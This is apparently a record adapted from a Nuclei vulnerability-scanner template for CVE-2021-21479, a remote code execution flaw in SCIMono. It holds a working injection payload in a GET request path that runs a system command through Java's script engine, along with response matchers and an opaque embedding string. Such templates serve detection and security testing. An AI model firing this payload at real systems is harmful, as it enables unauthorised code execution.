# Slot: becef5d236f9afb6
## Domain
security/nuclei/critical

## Invariant
SCIMono <0.0.19 - Remote Code Execution

## Context
tags: cve, cve2021, scimono, rce, sap, vkev, vuln
cwe: CWE-74
provenance: nuclei-templates/http/cves/2021/CVE-2021-21479.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/Schemas/$%7B\'\'.class.forName(\'javax.script.ScriptEngineManager\').newInstance().getEngineByName(\'js\').eval(\'java.lang.Runtime.getRuntime().exec("id")\')%7D']

## Gate
- word part=body values=['The attribute value', 'java.lang.UNIXProcess@', 'has invalid value!', '"status" : "400"'] cond=and

## Embedding
+PP45x75/xHxBxD8FAEL/vgCA/gRAQLu+wr7/P3I8/j+BQwG/+39CwkF4QUA+QYGCwoA8/AEAu4QCfAUDQHMDQgLAvDzBPX8/hAHBfvuAPbn9fwHAg35MSEMAgEjAuEPJAD8f/772vMbAvnoAAUNBxLzDO0ICfQEBQIR7xcLER//DgsC/QUMBgjvF/X7AgjxCAjoC/TxDB3vCPICEw/3B//x/ykC0gkPDfvuABHZBfkHFfIa6vcCDg0D8wQG/+f3Aw4QBwTrAvoiFwf05u7v+QUB7wcUCs8P9x4SCPIO7owH9ObwAPvu//sSHu/K+uck6u8D+uv67g/7KAEU6wL9DdUK/AEXBQf1BQrmC/MD+xP2AxEQEgb28wL9CBgG7PQXABLrK+/7KusBCQr0/AcIBPIP/vkQBfsg8fXy/PgR+Jr1CQH4/RXgzQT3C/79Ag0e9Q34+/8vC/oD8hAN++wUDvwLEAH+DPjvCPr0Ae3/9BH6A/3s/B4PC+/j/Q/uEAb0

## Metadata
- source: marked
- severity: critical
